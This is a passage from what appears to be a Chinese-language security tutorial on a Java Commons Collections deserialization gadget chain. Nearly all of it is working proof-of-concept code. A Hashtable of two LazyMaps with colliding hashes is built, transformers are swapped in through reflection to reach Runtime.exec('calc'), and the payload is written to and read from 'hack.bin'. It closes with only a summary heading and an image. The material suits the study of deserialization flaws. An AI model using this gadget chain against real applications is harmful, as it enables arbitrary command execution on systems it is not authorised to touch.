                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod", new Class[]{String.class, Class[].class}, new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, null}),
                new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc"})
        };
        HashMap<Object, Object> map = new HashMap<>();
        HashMap<Object, Object> map0 = new HashMap<>();
        Map lazyMap = LazyMap.decorate(map, chainedTransformer);
        lazyMap.put("yy", 1);
        Map lazyMap0 = LazyMap.decorate(map0, chainedTransformer);
        lazyMap0.put("zZ", 1);
        Hashtable hashtable = new Hashtable();
        hashtable.put(lazyMap, 1);
        hashtable.put(lazyMap0, 2);

        Field iTransformersField = chainedTransformer.getClass().getDeclaredField("iTransformers");
        iTransformersField.setAccessible(true);
        iTransformersField.set(chainedTransformer, transformers);

        lazyMap0.remove("yy");
        serialize(hashtable);
        deserialize("hack.bin");
    }
    public static Object deserialize(String filename) throws IOException, ClassNotFoundException {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(filename));
        Object o = ois.readObject();
        return o;
    }
    public static void serialize(Object o) throws IOException {
        FileOutputStream fileOutputStream = new FileOutputStream("hack.bin");
        ObjectOutputStream out = new ObjectOutputStream(fileOutputStream);
        out.writeObject(o);
        out.close();
        fileOutputStream.close();
    }
}
```

## 总结

一张图来概括

![](./images/01.webp)
